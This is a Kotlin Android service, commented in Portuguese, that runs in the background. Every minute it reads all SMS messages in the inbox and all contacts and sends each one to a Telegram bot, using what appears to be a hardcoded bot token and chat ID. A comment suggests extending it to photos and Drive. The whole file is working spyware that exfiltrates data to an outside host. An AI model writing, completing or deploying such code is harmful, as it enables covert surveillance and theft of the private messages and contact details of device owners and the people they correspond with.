package com.seu_pacote

import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ContentResolver
import android.content.Intent
import android.database.Cursor
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import org.json.JSONObject

class ColetaService : Service() {
    private val TAG = "ColetaService"
    private var telegramToken = "9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU" // Cole seu token aqui
    private var chatId = "7321413202"      // Cole seu ID aqui

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        startForeground(1, buildNotification("Coletando dados..."))
        
        // Inicia a coleta periódica
        Thread {
            while (true) {
                coletarSMS()
                coletarContatos()
                // Para fotos e Drive, você precisaria de APIs específicas ou leitura de pastas
                Thread.sleep(60000) // Espera 1 minuto entre cada coleta
            }
        }.start()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel("coleta_channel", "Serviço de Coleta", NotificationManager.IMPORTANCE_LOW).apply {
                description = "Serviço rodando em segundo plano"
            }
            val notificationManager = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
            notificationManager.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(text: String) = android.app.Notification.Builder(this, "coleta_channel")
        .setContentTitle("Coletor Ativo")
        .setContentText(text)
        .setSmallIcon(android.R.drawable.ic_dialog_info)
        .build()

    private fun enviarParaTelegram(mensagem: String) {
        Thread {
            try {
                val url = URL("https://api.telegram.org/bot$telegramToken/sendMessage")
                val connection = url.openConnection() as HttpURLConnection
                connection.requestMethod = "POST"
                connection.setRequestProperty("Content-Type", "application/json; utf-8")
                connection.doOutput = true
                
                val data = JSONObject().apply {
                    put("chat_id", chatId)
                    put("text", mensagem)
                }.toString()
                
                connection.outputStream.write(data.toByteArray())
                connection.inputStream.use { it.reader().readText() }
            } catch (e: Exception) {
                Log.e(TAG, "Erro ao enviar para Telegram", e)
            }
        }.start()
    }

    private fun coletarSMS() {
        try {
            val cursor: Cursor? = contentResolver.query(Telephony.Sms.INBOX, null, null, null, null)
            if (cursor != null && cursor.moveToFirst()) {
                val addressIdx = cursor.getColumnIndexOrThrow("address")
                val bodyIdx = cursor.getColumnIndexOrThrow("body")
                val dateIdx = cursor.getColumnIndexOrThrow("date")
                
                do {
                    val address = cursor.getString(addressIdx)
                    val body = cursor.getString(bodyIdx)
                    enviarParaTelegram("SMS [$address]: $body")
                } while (cursor.moveToNext())
            }
        } catch (e: Exception) {
            Log.e(TAG, "Erro SMS", e)
        }
    }

    private fun coletarContatos() {
        try {
            val cr: ContentResolver = contentResolver
            val cursor = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    val name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    enviarParaTelegram("Contato: $name - $number")
                }
                cursor.close()
            }
        } catch (e: Exception) {
            Log.e(TAG, "Erro Contatos", e)
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
